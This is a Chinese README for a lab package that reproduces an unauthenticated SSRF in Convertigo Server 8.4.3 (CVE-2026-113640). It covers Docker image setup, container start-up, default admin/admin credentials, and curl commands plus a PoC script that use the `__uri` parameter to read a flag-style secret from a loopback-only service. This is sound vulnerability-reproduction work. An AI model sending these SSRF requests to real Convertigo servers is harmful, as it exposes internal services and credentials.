# Convertigo Server 8.4.3 漏洞复现交付（CVE-2026-113640）

本目录是 Convertigo Server 8.4.3 的漏洞复现交付：种子 CVE-2026-113640（公共 HTTP 事务的
`__uri` 请求参数可完整替换事务目标地址，未认证远程 SSRF 读取服务器可达的内网资源）。
每条漏洞的三件套为 `poc/cve-<id>.py`、`REPORT-CVE-<id>.md`、`evidence/CVE-<id>.pcap`，
登记在 `MANIFEST.json`。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-113640 | PASS | 44 | evidence/CVE-2026-113640.pcap | poc/cve-2026-113640.py | REPORT-CVE-2026-113640.md | unauthenticated GET /convertigo/projects/ssrfdemo/.pxml with __project=ssrfdemo&__connector=httpconn&__transaction=fetchtx and __uri=http://127.0.0.1:8899/internal/secret -> HTTP 200 response contains INTERNAL-ONLY-SECRET internal-admin-token=flag{c8o-ssrf-internal-only}; control without __uri returned BENIGN-CONFIGURED-TARGET-OK; internal service is loopback-only (not reachable from host) |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 1. 交付物与镜像导入

- 镜像 tag：`convertigo:8.4.3`（`image.role = repro`）
- 镜像 digest：`sha256:a4b7de4412e121e7b161039c75b8e45504d006f51eab81623baa56ad0e0f98c8`
- 镜像大小：506,461,151 字节
- 外部 tar（**不在交付目录内**）：`/home/wsl/chat/docker_tar/convertigo_8.4.3.tar`
  （外部 tar 目录 `/home/wsl/chat/docker_tar/`）
  - tar sha256：见 `MANIFEST.json` 的 `image.tar_sha256`
  - tar 字节数：见 `MANIFEST.json` 的 `image.tar_bytes`
  - 校验和以本目录 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准（本交付
    不生成 `.tar.sha256` 伴生文件，也不依赖它）。

导入与校验：

```bash
# 1) 校验 tar（应与 MANIFEST.json 的 image.tar_sha256 / image.tar_bytes 一致）
ls -l /home/wsl/chat/docker_tar/convertigo_8.4.3.tar
sha256sum /home/wsl/chat/docker_tar/convertigo_8.4.3.tar

# 2) 导入镜像（也可以用 *.tar 自发现：ls /home/wsl/chat/docker_tar/ 找到 tar 后 docker load -i <tar>）
docker load -i /home/wsl/chat/docker_tar/convertigo_8.4.3.tar
docker image inspect -f '{{.Id}} {{.Size}}' convertigo:8.4.3
```

导入后 `docker image inspect` 应显示 digest
`sha256:a4b7de4412e121e7b161039c75b8e45504d006f51eab81623baa56ad0e0f98c8`、大小 506,461,151 字节。

镜像构成：多阶段构建。builder 用 `eclipse-temurin:21-jdk-jammy` 解包 Apache Tomcat 9.0.125
（上游 dlcdn 发行包）与 Convertigo 官方 8.4.3 WAR（GitHub release `8.4.3` 资产
`convertigo-8.4.3.war`，163,692,588 字节）并编译辅助服务；runtime 用
`eclipse-temurin:21-jre-jammy`，只保留 `/usr/local/tomcat`（不含 docs/examples/manager/host-manager）、
`/opt/victim`（回环辅助服务类）、`/workspace/projects/ssrfdemo`（复现用 Convertigo 项目）与入口脚本。
构建材料在 `docker/`、`work/`、`docs/`（构建期目录，交付前由 `clean-delivery.sh` 归档移出）。

## 2. 镜像瘦身审计摘要

- `slimming.profile = repro-rebuild`（允许重建瘦身）
- `before_bytes = 840,193,127`（单阶段 naive 构建：JDK 底座 + 构建期 tar/war COPY 层留在镜像中）
- `after_bytes = 506,461,151`（最终多阶段 runtime 镜像）
- `verified_digest = sha256:a4b7de4412e121e7b161039c75b8e45504d006f51eab81623baa56ad0e0f98c8`
- `methods`：`multi-stage-build`、`jdk-to-jre-runtime-base`、`drop-build-download-layers`、
  `drop-tomcat-docs-examples-manager`

（before/after 字节数与 digest 均由 `slim-audit.sh` 在最终验证之后实测写入 `MANIFEST.json`；
naive 对比镜像 `convertigo:8.4.3-before` 只用于前后对比，不在交付 tar 内。）

## 3. 启动容器

推荐用固定端口映射（**只绑 `127.0.0.1`**，与下方 PoC 命令一致）：

```bash
docker rm -f w014-convertigo 2>/dev/null || true
docker run -d --name w014-convertigo -p 127.0.0.1:28081:28080 convertigo:8.4.3
sleep 8
docker logs w014-convertigo | grep -E "Convertigo engine started|Server startup"
```

- 容器内服务：Apache Tomcat 9 监听 **28080**，Web 应用上下文 `/convertigo`（Convertigo Server
  8.4.3）。入口脚本 `/usr/local/bin/entrypoint.sh` 先启动两个**仅绑定容器回环 127.0.0.1** 的辅助
  HTTP 服务，再前台启动 Tomcat（`catalina.sh run`）：
  - `127.0.0.1:8898`：公共事务 HttpConnector 的配置目标（对照用，返回 `BENIGN-CONFIGURED-TARGET-OK`）
  - `127.0.0.1:8899`：内网服务（攻击目标），`/internal/secret` 返回
    `INTERNAL-ONLY-SECRET internal-admin-token=flag{c8o-ssrf-internal-only}`，其它路径返回 `not found`
- 用 `docker run -itdP convertigo:8.4.3` 也可以，但 `-P` 每次重新分配宿主端口（必须用
  `docker port w014-convertigo 28080` 现查），且 `-P` 会发布到宿主所有接口——仅限隔离实验网。
- 默认凭据：Convertigo 管理控制台 `http://127.0.0.1:28081/convertigo/admin` 默认 `admin / admin`
  （本镜像首次启动时由 Convertigo 自动生成默认配置）。漏洞复现**不需要任何凭据**，全程匿名请求。
- 复现用项目：`/workspace/projects/ssrfdemo/ssrfdemo.xml`（Convertigo 项目 XML），含
  HttpConnector `httpconn`（server=127.0.0.1、port=8898）与 `accessibility=Public` 的
  HttpTransaction `fetchtx`。

## 4. 一键验证

```bash
# 对照：不带 __uri，访问配置目标 → BENIGN-CONFIGURED-TARGET-OK
curl -s --noproxy '*' "http://127.0.0.1:28081/convertigo/projects/ssrfdemo/.pxml?__project=ssrfdemo&__connector=httpconn&__transaction=fetchtx"

# 触发：带 __uri 覆盖目标为内网服务 → INTERNAL-ONLY-SECRET ...
curl -s --noproxy '*' -G \
  --data-urlencode "__project=ssrfdemo" --data-urlencode "__connector=httpconn" \
  --data-urlencode "__transaction=fetchtx" \
  --data-urlencode "__uri=http://127.0.0.1:8899/internal/secret" \
  "http://127.0.0.1:28081/convertigo/projects/ssrfdemo/.pxml"

# 或者直接跑 PoC（末行应为 REPRO_VERDICT: PASS ...）
python3 poc/cve-2026-113640.py --target http://127.0.0.1:28081
```

完整验证（抓包 + nonce 绑定）见 `REPORT-CVE-2026-113640.md` §4；
`repro-verify.sh poc/cve-2026-113640.py --target http://127.0.0.1:28081 --cve CVE-2026-113640 --update-manifest`
（需已有 `evidence/CVE-2026-113640.pcap` 或加 `--capture-port 28081`）。

## 5. 已知现象（不是镜像坏了）

- **启动需要约 5–10 秒**：Tomcat + Convertigo Engine 初始化，看到日志
  `Convertigo engine started` 后再发请求。首次启动会创建 `/workspace/configuration` 等默认配置。
- **HTTP 会话数限制**：Convertigo Standard/Community 版限制并发 HTTP 会话数量（实测约 5 个后
  报 `No more HTTP session available for this Standard Edition`，HTTP 200 但文档里是错误元素）。
  PoC 使用 cookie jar 复用同一个 `JSESSIONID` 完成全部请求；若在同一容器上反复手工重跑，
  先 `docker restart w014-convertigo`。
- **抓包时机**：`capture-pcap.sh start` 返回后立即发请求时，dumpcap 抓包可能错过后续请求帧
  （实测一体化 `repro-verify --capture-port` 只抓到 5 帧、仅对照请求）。建议 `start` 后等
  1 秒再跑 PoC，`stop`/`archive` 后已归档的 `evidence/CVE-2026-113640.pcap` 覆盖 4 个请求共 44 帧。
- **内网服务不可从宿主访问**：`127.0.0.1:8899` 只绑定容器回环；宿主 `curl http://<容器IP>:8899/...`
  会被拒（连接被拒 / HTTP 000），这是预期现象，正好用于证明 SSRF 由服务端发起。

## 6. 安全声明

- 本镜像用于**隔离实验环境**的漏洞复现：内置管理控制台默认口令 `admin / admin` 很弱，
  内置项目与辅助服务均不应暴露到公网或不可信网络。
- 启动示例把宿主端口绑在 `127.0.0.1`；请勿改用 `0.0.0.0` 或 `-P` 暴露到共享网络。
- 不要用本镜像承载真实业务数据或作为生产镜像。

## 7. 边界（这个环境能证明什么、不能证明什么）

- 能证明：Convertigo Server 8.4.3 中，一个 accessibility=Public 的 HTTP 事务在**未认证**情况下
  会按请求参数 `__uri` 完整替换目标 URL，从服务器侧访问仅容器回环可达的内网地址并回显响应体
  （对照请求只访问配置目标）。
- 不能证明：修复版本（8.4.4 / 8.3.14）的运行时行为（本交付只做源码差异核对，见报告 §7）；
  其它入口/协议（`.json`、POST 事务、HTTPS 28443、反向代理部署）；真实内网目标（本镜像以内置
  回环服务模拟）。
- 运行时底座为 JDK21 JRE + Tomcat 9.0.125（上游官方镜像为 JDK25），WAR 为官方 8.4.3 release；
  未在官方 JDK25 镜像上重复验证（镜像中心拉取过慢）。

## 8. 文件清单

- `MANIFEST.json` —— 交付契约（镜像 digest / slimming / tar 校验和 / CVE 条目与 nonce）
- `REPORT-CVE-2026-113640.md` —— 复现报告（判定、环境、步骤、PCAP 摘要、边界）
- `poc/cve-2026-113640.py` —— 单文件 PoC（对照 + 触发 + 重放 + 任意路径，共 4 个请求）
- `evidence/CVE-2026-113640.pcap` + `evidence/SHA256SUMS` + `evidence/MAP.tsv`
- `docs/CVE-2026-113640-nvd-candidates.md` —— 扩展候选文档（如有检索结果；未尝试的候选只记在正文）
- `README.md` —— 本文件
